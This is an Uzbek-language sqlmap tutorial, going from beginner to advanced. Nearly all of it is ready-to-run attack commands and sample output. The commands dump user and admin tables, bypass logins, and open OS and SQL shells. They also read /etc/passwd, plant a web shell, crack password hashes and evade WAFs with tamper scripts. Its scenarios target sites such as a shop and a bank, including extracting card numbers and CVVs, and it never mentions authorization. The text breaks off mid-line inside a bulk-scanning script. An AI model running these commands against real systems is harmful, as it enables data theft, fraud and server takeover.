# SQLMap - Noldan Professional Darajagacha To'liq Qo'llanma

## 📚 Mundarija
1. [SQL Injection nima?](#sql-injection-nima)
2. [SQLMap asoslari](#sqlmap-asoslari)
3. [Oddiy misollar (Beginner)](#level-1-beginner)
4. [O'rtacha misollar (Intermediate)](#level-2-intermediate)
5. [Professional misollar (Advanced)](#level-3-advanced)
6. [WAF Bypass texnikalari](#waf-bypass)
7. [Real-world scenarios](#real-world-scenarios)

---

## SQL Injection nima?

### Oddiy tushuntirish

Tasavvur qiling, siz do'konga kirib sotuvchiga aytasiz:
- "Menga ID=5 bo'lgan mahsulotni ko'rsating"

Sotuvchi database'ga boradi va topib keladi. Lekin agar siz aytasangiz:
- "Menga ID=5 yoki 1=1 bo'lgan mahsulotni ko'rsating"

1=1 har doim to'g'ri bo'lgani uchun, sotuvchi BARCHA mahsulotlarni olib keladi!

### Texnik tushuntirish

**Normal holat:**
```sql
SELECT * FROM users WHERE id = 5;
```
Bu faqat ID=5 bo'lgan userni qaytaradi.

**SQL Injection:**
```sql
SELECT * FROM users WHERE id = 5 OR 1=1;
```
1=1 har doim TRUE bo'lgani uchun, BARCHA userlar qaytariladi!

### SQL Injection turlari

1. **Error-based** - Database error message orqali
2. **Union-based** - UNION buyrug'i orqali
3. **Boolean-based blind** - TRUE/FALSE javob orqali
4. **Time-based blind** - Vaqt kechikishi orqali
5. **Stacked queries** - Bir nechta query birgalikda

---

## SQLMap asoslari

### SQLMap nima?

SQLMap - bu SQL Injection zaifliklarini avtomatik topish va exploit qilish uchun Python dasturi.

### O'rnatish

```bash
# Kali Linux'da allaqachon o'rnatilgan
sqlmap --version

# Agar yo'q bo'lsa:
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev
cd sqlmap-dev
python sqlmap.py --version

# Yoki apt orqali:
sudo apt install sqlmap
```

### Asosiy tushunchalar

#### Target (Nishon)
- `-u` yoki `--url` - Test qilinadigan URL
- `-r` - HTTP request file (Burp'dan)
- `-g` - Google dork orqali qidirish

#### Injection nuqtasi
- GET parametr: `?id=1`
- POST parametr: `username=admin&password=123`
- Cookie: `sessionid=abc123`
- HTTP Header: `User-Agent`, `Referer`

#### Database'dan ma'lumot olish
- `--dbs` - Barcha database'larni ko'rish
- `-D database_name` - Ma'lum database'ni tanlash
- `--tables` - Table'larni ko'rish
- `-T table_name` - Ma'lum table'ni tanlash
- `--columns` - Column'larni ko'rish
- `-C column1,column2` - Ma'lum column'larni tanlash
- `--dump` - Ma'lumotlarni olish

---

## Level 1: BEGINNER

### Misol 1: Eng oddiy GET parametr

```bash
sqlmap -u "http://testsite.com/product.php?id=1"
```

**Bu yerda nima bo'ladi?**

1. SQLMap `id=1` parametrini test qiladi
2. Turli payload'lar yuboradi:
   - `id=1'` (apostrophe)
   - `id=1"` (double quote)
   - `id=1 AND 1=1`
   - `id=1 OR 1=1`
3. Agar zaiflik topilsa, database haqida ma'lumot beradi

**Output misoli:**
```
[INFO] testing connection to the target URL
[INFO] testing if the target URL content is stable
[INFO] testing if GET parameter 'id' is dynamic
[INFO] GET parameter 'id' appears to be dynamic
[INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable
[INFO] testing for SQL injection on GET parameter 'id'
[INFO] testing 'MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause'
GET parameter 'id' is vulnerable. Do you want to keep testing? [y/N]
```

### Misol 2: Database'larni ko'rish

```bash
sqlmap -u "http://testsite.com/product.php?id=1" --dbs
```

**Natija:**
```
available databases [3]:
[*] information_schema
[*] mysql
[*] shop_database
```

**Izoh:** Bu yerda 3 ta database bor. Biz `shop_database`'ni tekshiramiz.

### Misol 3: Table'larni ko'rish

```bash
sqlmap -u "http://testsite.com/product.php?id=1" -D shop_database --tables
```

**Natija:**
```
Database: shop_database
[5 tables]
+-----------+
| products  |
| users     |
| orders    |
| admins    |
| payments  |
+-----------+
```

**Izoh:** `users` va `admins` table'lari qiziq ko'rinadi!

### Misol 4: Column'larni ko'rish

```bash
sqlmap -u "http://testsite.com/product.php?id=1" -D shop_database -T users --columns
```

**Natija:**
```
Database: shop_database
Table: users
[5 columns]
+----------+-------------+
| Column   | Type        |
+----------+-------------+
| id       | int(11)     |
| username | varchar(50) |
| password | varchar(50) |
| email    | varchar(100)|
| role     | varchar(20) |
+----------+-------------+
```

### Misol 5: Ma'lumotlarni dump qilish

```bash
sqlmap -u "http://testsite.com/product.php?id=1" -D shop_database -T users --dump
```

**Natija:**
```
Database: shop_database
Table: users
[3 entries]
+----+----------+------------------+------------------------+-------+
| id | username | password         | email                  | role  |
+----+----------+------------------+------------------------+-------+
| 1  | admin    | 5f4dcc3b5aa765d6 | admin@testsite.com     | admin |
| 2  | john     | 098f6bcd4621d373 | john@example.com       | user  |
| 3  | sarah    | 5ebe2294ecd0e0f0 | sarah@example.com      | user  |
+----+----------+------------------+------------------------+-------+
```

**Izoh:** Password'lar hash ko'rinishda. Keyinchalik crack qilamiz.

---

## Level 2: INTERMEDIATE

### Misol 6: POST request bilan

Web sahifada login form bor deylik:
```html
<form method="POST" action="login.php">
    <input name="username">
    <input name="password">
    <button>Login</button>
</form>
```

**SQLMap command:**
```bash
sqlmap -u "http://testsite.com/login.php" --data="username=admin&password=123" -p username
```

**Parametrlar:**
- `--data` - POST data
- `-p username` - Faqat `username` parametrini test qil

**Nima bo'ladi?**
SQLMap `username` parametriga turli payload'lar qo'yadi:
```
username=admin' OR '1'='1&password=123
username=admin' AND 1=1-- -&password=123
username=admin' UNION SELECT NULL-- -&password=123
```

### Misol 7: Cookie bilan

Ba'zi saytlar cookie orqali authentication qiladi:

```bash
sqlmap -u "http://testsite.com/dashboard.php" --cookie="PHPSESSID=abc123; user_id=5" -p user_id
```

**Izoh:** 
- Cookie'dagi `user_id` parametrini test qiladi
- Agar zaif bo'lsa, boshqa user'ning ma'lumotlarini olish mumkin

### Misol 8: Burp Suite request file bilan

**Nega kerak?**
Murakkab requestlar uchun (Custom headers, cookies, POST data).

**Qanday qilish:**

1. Burp Suite'da request'ni intercept qiling
2. Right-click → "Copy to file" → `request.txt` sifatida saqlang
3. SQLMap'da ishlatilng:

```bash
sqlmap -r request.txt -p id
```

**request.txt misoli:**
```http
POST /login HTTP/1.1
Host: testsite.com
User-Agent: Mozilla/5.0
Content-Type: application/x-www-form-urlencoded
Cookie: session=xyz789
Content-Length: 35

username=admin&password=test123
```

### Misol 9: Level va Risk sozlash

```bash
sqlmap -u "http://testsite.com/product.php?id=1" --level=5 --risk=3
```

**Level (1-5):**
- Level 1: Faqat GET/POST parametrlar
- Level 2: Cookie ham test qilinadi
- Level 3: User-Agent, Referer test qilinadi
- Level 4-5: Ko'proq payload'lar

**Risk (1-3):**
- Risk 1: Xavfsiz payload'lar
- Risk 2: Time-based payload'lar
- Risk 3: OR-based payload'lar (Ma'lumotlarni o'chirishi mumkin!)

**Ogohlantirish:** `--risk=3` production'da xavfli!

### Misol 10: Technique tanlash

```bash
sqlmap -u "http://testsite.com/product.php?id=1" --technique=BEUST
```

**Technique turlari:**
- **B** - Boolean-based blind
- **E** - Error-based
- **U** - Union query-based
- **S** - Stacked queries
- **T** - Time-based blind

**Misol:**
Faqat Union va Error-based test qilish:
```bash
sqlmap -u "http://testsite.com/product.php?id=1" --technique=UE
```

---

## Level 3: ADVANCED

### Misol 11: Batch mode (No interaction)

```bash
sqlmap -u "http://testsite.com/product.php?id=1" --batch --dbs
```

**`--batch` nima qiladi?**
- Barcha savolga avtomatik "Yes" javob beradi
- Script'larda ishlatish uchun qulay
- Manual confirm kerak emas

### Misol 12: Threads (Tezlashtirish)

```bash
sqlmap -u "http://testsite.com/product.php?id=1" --threads=10 --dbs
```

**Izoh:**
- `--threads=10` - 10 ta parallel request
- Default: 1 thread
- Ko'proq thread = tezroq, lekin server load ko'proq

### Misol 13: Timeout va Delay

```bash
sqlmap -u "http://testsite.com/product.php?id=1" --timeout=30 --delay=2
```

**Parametrlar:**
- `--timeout=30` - Har bir request 30 soniya kutsin
- `--delay=2` - Har bir request orasida 2 soniya pauza
- `--safe-freq=5` - Har 5 request'da normal request yubor (detection bypass)

### Misol 14: User-Agent va Headers

```bash
sqlmap -u "http://testsite.com/product.php?id=1" \
  --user-agent="Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X)" \
  --header="X-Forwarded-For: 127.0.0.1" \
  --header="Accept-Language: en-US"
```

**Nega kerak?**
- Ba'zi saytlar faqat ma'lum User-Agent qabul qiladi
- WAF bypass uchun
- IP restriction bypass uchun

### Misol 15: Proxy orqali

```bash
sqlmap -u "http://testsite.com/product.php?id=1" --proxy="http://127.0.0.1:8080"
```

**Use case:**
- Burp Suite orqali traffic ko'rish
- Tor orqali anonymous bo'lish
- Traffic analyze qilish

**Burp Suite bilan:**
```bash
sqlmap -u "http://testsite.com/product.php?id=1" --proxy="http://127.0.0.1:8080" --proxy-cred="user:pass"
```

### Misol 16: DBMS tanlash

Agar database turini bilsangiz, tezroq bo'ladi:

```bash
sqlmap -u "http://testsite.com/product.php?id=1" --dbms=MySQL
```

**DBMS turlari:**
- MySQL
- PostgreSQL
- Microsoft SQL Server
- Oracle
- SQLite

### Misol 17: OS Shell olish

Agar database privileged bo'lsa, OS shell olish mumkin:

```bash
sqlmap -u "http://testsite.com/product.php?id=1" --os-shell
```

**Qanday ishlaydi:**
1. SQLMap file yozish imkoniyatini tekshiradi
2. Web shell yuklaydi (PHP/ASP)
3. Siz command yozasiz: `ls -la`, `whoami`, etc.

**Misol interaction:**
```
os-shell> whoami
www-data

os-shell> ls /var/www/html
index.php
config.php
admin.php
```

### Misol 18: SQL Shell olish

```bash
sqlmap -u "http://testsite.com/product.php?id=1" --sql-shell
```

**Direct SQL query yozish:**
```
sql-shell> SELECT user FROM mysql.user;
[*] root
[*] admin
[*] webapp

sql-shell> SELECT @@version;
[*] 5.7.33-0ubuntu0.18.04.1
```

### Misol 19: File o'qish va yozish

**File o'qish:**
```bash
sqlmap -u "http://testsite.com/product.php?id=1" --file-read="/etc/passwd"
```

**File yozish:**
```bash
sqlmap -u "http://testsite.com/product.php?id=1" --file-write="shell.php" --file-dest="/var/www/html/uploads/shell.php"
```

**Izoh:**
- Database user'ning file permission'lari kerak
- Odatda `FILE` privilege kerak

### Misol 20: Password hash'larni crack qilish

```bash
sqlmap -u "http://testsite.com/product.php?id=1" -D shop_database -T users --dump --crack
```

**Nima bo'ladi:**
1. Password hash'lari dump qilinadi
2. Avtomatik crack qilinadi (common wordlist)
3. Result ko'rsatiladi

**Output:**
```
[INFO] cracking hashes for table 'users'
[INFO] using hash method 'md5_generic_passwd'
Database: shop_database
Table: users
+----------+----------+----------------+
| username | password | password_hash  |
+----------+----------+----------------+
| admin    | admin123 | 5f4dcc3b5aa... |
| john     | password | 098f6bcd462... |
+----------+----------+----------------+
```

---

## WAF Bypass

### WAF nima?

**Web Application Firewall** - Zaiflik exploitation'dan himoya qiladi.

### WAF detection

```bash
sqlmap -u "http://testsite.com/product.php?id=1" --identify-waf
```

**Output:**
```
[INFO] checking if the target is protected by some kind of WAF/IPS
[INFO] the back-end DBMS is MySQL
[INFO] testing 'Cloudflare'
[INFO] confirming 'Cloudflare'
[WARNING] WAF/IPS identified 'Cloudflare'
```

### Tamper Scripts

Tamper script'lar payload'larni o'zgartiradi, WAF bypass qilish uchun.

**1. space2comment - Bo'shliqni comment bilan almashtirish**
```bash
sqlmap -u "http://testsite.com/product.php?id=1" --tamper=space2comment
```

**Misol:**
- Original: `SELECT * FROM users`
- Tampered: `SELECT/**/FROM/**/users`

**2. charencode - Char encoding**
```bash
sqlmap -u "http://testsite.com/product.php?id=1" --tamper=charencode
```

**Misol:**
- Original: `SELECT`
- Tampered: `CHAR(83,69,76,69,67,84)`

**3. randomcase - Random case**
```bash
sqlmap -u "http://testsite.com/product.php?id=1" --tamper=randomcase
```

**Misol:**
- Original: `SELECT`
- Tampered: `sElEcT`, `SeLeCt`, `SeLECt`

**4. Multiple tamper scripts**
```bash
sqlmap -u "http://testsite.com/product.php?id=1" --tamper=space2comment,randomcase,charencode
```

### Popular Tamper Scripts

```bash
# Cloudflare bypass
--tamper=between,randomcase,space2comment

# ModSecurity bypass
--tamper=modsecurityversioned,space2comment,charencode

# General bypass
--tamper=apostrophemask,apostrophenullencode,base64encode,between,charencode,charunicodeencode,equaltolike,greatest,ifnull2ifisnull,multiplespaces,nonrecursivereplacement,percentage,randomcase,securesphere,space2comment,space2plus,space2randomblank,unionalltounion,unmagicquotes
```

### Custom Tamper Script

**File: `custom_tamper.py`**
```python
#!/usr/bin/env python

from lib.core.enums import PRIORITY

__priority__ = PRIORITY.NORMAL

def tamper(payload, **kwargs):
    """
    Custom tamper script
    >>> tamper('SELECT * FROM users')
    'SeLeCt * FrOm users'
    """
    return payload.replace(' ', '/**/').replace('SELECT', 'sElEcT')
```

**Ishlatish:**
```bash
sqlmap -u "http://testsite.com/product.php?id=1" --tamper=custom_tamper
```

---

## Real-World Scenarios

### Scenario 1: Login Bypass

**Vazifa:** Admin panel'ga kirish, parolsiz.

**URL:** `http://admin.testsite.com/login.php`

**1. Oddiy test:**
```bash
sqlmap -u "http://admin.testsite.com/login.php" \
  --data="username=admin&password=test" \
  -p username \
  --technique=B \
  --batch
```

**2. Agar zaif bo'lsa:**
```sql
username: admin' OR '1'='1'-- -
password: (anything)
```

**Bu SQL query hosil qiladi:**
```sql
SELECT * FROM users WHERE username='admin' OR '1'='1'-- -' AND password='test'
```

`'1'='1'` doim TRUE, shuning uchun login successful!

### Scenario 2: E-commerce sayt - Product ID

**Vazifa:** Boshqa user'larning order'larini ko'rish.

**URL:** `http://shop.com/order.php?id=123`

**1. Test:**
```bash
sqlmap -u "http://shop.com/order.php?id=123" --dbs --batch
```

**2. Agar zaif bo'lsa, order'larni dump qilish:**
```bash
sqlmap -u "http://shop.com/order.php?id=123" \
  -D shop_db \
  -T orders \
  --dump \
  --where="status='completed'" \
  --batch
```

**3. User'larning credit card info'sini olish:**
```bash
sqlmap -u "http://shop.com/order.php?id=123" \
  -D shop_db \
  -T payment_methods \
  -C user_id,card_number,cvv,expiry \
  --dump
```

### Scenario 3: Search functionality

**Vazifa:** Search form orqali database dump qilish.

**URL:** `http://news.com/search.php?query=security`

**1. Test (GET parametr):**
```bash
sqlmap -u "http://news.com/search.php?query=security" --dbs
```

**2. Agar WAF bor bo'lsa:**
```bash
sqlmap -u "http://news.com/search.php?query=security" \
  --tamper=space2comment,randomcase \
  --random-agent \
  --delay=2 \
  --dbs
```

### Scenario 4: REST API

**Vazifa:** JSON API'da SQL injection topish.

**Request:**
```http
POST /api/v1/users HTTP/1.1
Host: api.testsite.com
Content-Type: application/json

{"user_id": 5, "action": "view"}
```

**Burp'da request.txt sifatida saqlang:**

```bash
sqlmap -r request.txt \
  --dbms=PostgreSQL \
  --level=5 \
  --risk=3 \
  -p user_id \
  --batch
```

**Agar zaif bo'lsa:**
```json
{"user_id": "5 UNION SELECT username,password FROM admin_users-- -", "action": "view"}
```

### Scenario 5: Time-based Blind SQL Injection

**Vazifa:** Error message yo'q, lekin zaiflik bor.

**URL:** `http://bank.com/transfer.php?account=12345`

**Normal request:** 1 soniyada javob
**Payload bilan:** 10 soniyada javob (agar zaif bo'lsa)

**Test:**
```bash
sqlmap -u "http://bank.com/transfer.php?account=12345" \
  --technique=T \
  --time-sec=10 \
  --level=5 \
  --dbs
```

**Qanday ishlaydi:**
```sql
SELECT * FROM accounts WHERE id=12345 AND SLEEP(10)-- -
```

Agar server 10 soniya javob bermasa, zaiflik bor!

### Scenario 6: Second-order SQL Injection

**Vazifa:** Input saqlangandan keyin exploit qilinadi.

**Misol:**
1. Registration form'da: `username = admin'-- -`
2. Username database'ga saqlanadi
3. Profile page'da username o'qiladi va SQL query'ga qo'yiladi

**Test qilish qiyin**, lekin manual test:

```bash
# Step 1: Register
curl -X POST http://testsite.com/register \
  -d "username=admin'-- -&password=test123"

# Step 2: Login va profile'ga o'tish
curl -X GET http://testsite.com/profile \
  --cookie "session=xyz"

# Step 3: SQLMap bilan test
sqlmap -u "http://testsite.com/profile" \
  --cookie="session=xyz" \
  --second-order="http://testsite.com/profile" \
  --dbs
```

---

## SQLMap Cheat Sheet

### Basic Commands
```bash
# Oddiy GET parametr
sqlmap -u "http://site.com/page?id=1"

# POST data
sqlmap -u "http://site.com/login" --data="user=admin&pass=123"

# Cookie
sqlmap -u "http://site.com/page" --cookie="PHPSESSID=abc123"

# Request file (Burp)
sqlmap -r request.txt

# Specific parameter
sqlmap -u "http://site.com/page?id=1&cat=2" -p id
```

### Database Enumeration
```bash
# Database'lar
sqlmap -u "URL" --dbs

# Current database
sqlmap -u "URL" --current-db

# Table'lar
sqlmap -u "URL" -D database_name --tables

# Column'lar
sqlmap -u "URL" -D db_name -T table_name --columns

# Ma'lumotlar
sqlmap -u "URL" -D db_name -T table_name --dump

# Faqat ma'lum column'lar
sqlmap -u "URL" -D db_name -T table_name -C user,pass --dump

# WHERE condition bilan
sqlmap -u "URL" -D db_name -T users --dump --where="role='admin'"
```

### Advanced Options
```bash
# Level va Risk
sqlmap -u "URL" --level=5 --risk=3

# Technique
sqlmap -u "URL" --technique=BEUST

# Batch mode
sqlmap -u "URL" --batch

# Threads
sqlmap -u "URL" --threads=10

# Timeout
sqlmap -u "URL" --timeout=30

# Delay
sqlmap -u "URL" --delay=2

# Random User-Agent
sqlmap -u "URL" --random-agent

# Proxy
sqlmap -u "URL" --proxy="http://127.0.0.1:8080"

# Tamper
sqlmap -u "URL" --tamper=space2comment,randomcase

# DBMS
sqlmap -u "URL" --dbms=MySQL
```

### Exploitation
```bash
# OS Shell
sqlmap -u "URL" --os-shell

# SQL Shell
sqlmap -u "URL" --sql-shell

# File o'qish
sqlmap -u "URL" --file-read="/etc/passwd"

# File yozish
sqlmap -u "URL" --file-write="shell.php" --file-dest="/var/www/html/shell.php"

# Password crack
sqlmap -u "URL" -D db -T users --dump --crack
```

### WAF Bypass
```bash
# WAF detect
sqlmap -u "URL" --identify-waf

# Cloudflare bypass
sqlmap -u "URL" --tamper=between,randomcase,space2comment --random-agent

# ModSecurity bypass
sqlmap -u "URL" --tamper=modsecurityversioned,space2comment

# General bypass
sqlmap -u "URL" --tamper=apostrophemask,randomcase,space2comment --random-agent --delay=2
```

### Output Options
```bash
# Verbose
sqlmap -u "URL" -v 3

# Output to file
sqlmap -u "URL" --batch --output-dir=/tmp/sqlmap_results

# JSON output
sqlmap -u "URL" --batch --answers="follow=Y" --output-dir=/tmp/sqlmap --dump-format=JSON
```

---

## Common Errors va Solutions

### Error 1: "All tested parameters do not appear to be injectable"

**Sabab:**
- Parameter zaif emas
- WAF blocking qilyapti
- SQLMap payload'lari ishlamayapti

**Solution:**
```bash
# Level va Risk oshiring
sqlmap -u "URL" --level=5 --risk=3

# Tamper script qo'shing
sqlmap -u "URL" --tamper=space2comment,randomcase

# Technique o'zgartiring
sqlmap -u "URL" --technique=T

# Manual payload test qiling
curl "http://site.com/page?id=1' OR '1'='1"
```

### Error 2: "Target URL content is not stable"

**Sabab:**
- Page content har safar o'zgaradi (ads, timestamps)

**Solution:**
```bash
# String-compare emas, code-compare ishlatish
sqlmap -u "URL" --string="Welcome" --code=200

# Yoki ignore qilish
sqlmap -u "URL" --skip-static
```

### Error 3: Connection timeout

**Sabab:**
- Server sekin
- Firewall blocking
- Network issues

**Solution:**
```bash
# Timeout oshirish
sqlmap -u "URL" --timeout=60

# Delay qo'shish
sqlmap -u "URL" --delay=3

# Threads kamaytirish
sqlmap -u "URL" --threads=1
```

### Error 4: CAPTCHA

**Sabab:**
- Website CAPTCHA talab qilyapti

**Solution:**
```bash
# Manual login qiling va cookie ishlating
# 1. Browser'da login qiling
# 2. Cookie copy qiling
# 3. SQLMap'da ishlatilng

sqlmap -u "URL" --cookie="session=xyz123; user=admin"

# Yoki Burp request file ishlating
sqlmap -r request.txt
```

---

## Pro Tips

### 1. Session saqlash
```bash
# Session saqlash
sqlmap -u "URL" --batch --flush-session

# Eski session'dan davom etish
sqlmap -u "URL" --resume
```

### 2. Specific injection point
```bash
# Asterisk (*) bilan
sqlmap -u "http://site.com/page?id=1*&cat=2" --batch
```

### 3. Output parsing
```bash
# Database'larni file'ga saqlash
sqlmap -u "URL" --dbs --batch | grep "\[" | grep -v "INFO" > databases.txt

# Clean output
sqlmap -u "URL" --batch --answers="follow=Y" | grep -E "Database:|Table:"
```

### 4. Automation script
```bash
#!/bin/bash
# auto_sqlmap.sh

URLS_FILE="urls.txt"

while IFS= read -r url; do
    echo "[+] Testing: $url"
    sqlmap -u "$url" \
      --batch \
      --random-agent \
      --level=3 \
      --risk=2 \
      --threads=5 \
      --dbs \
      --output-dir="./results/$(echo $url | md5sum | cut -d' ' -f1
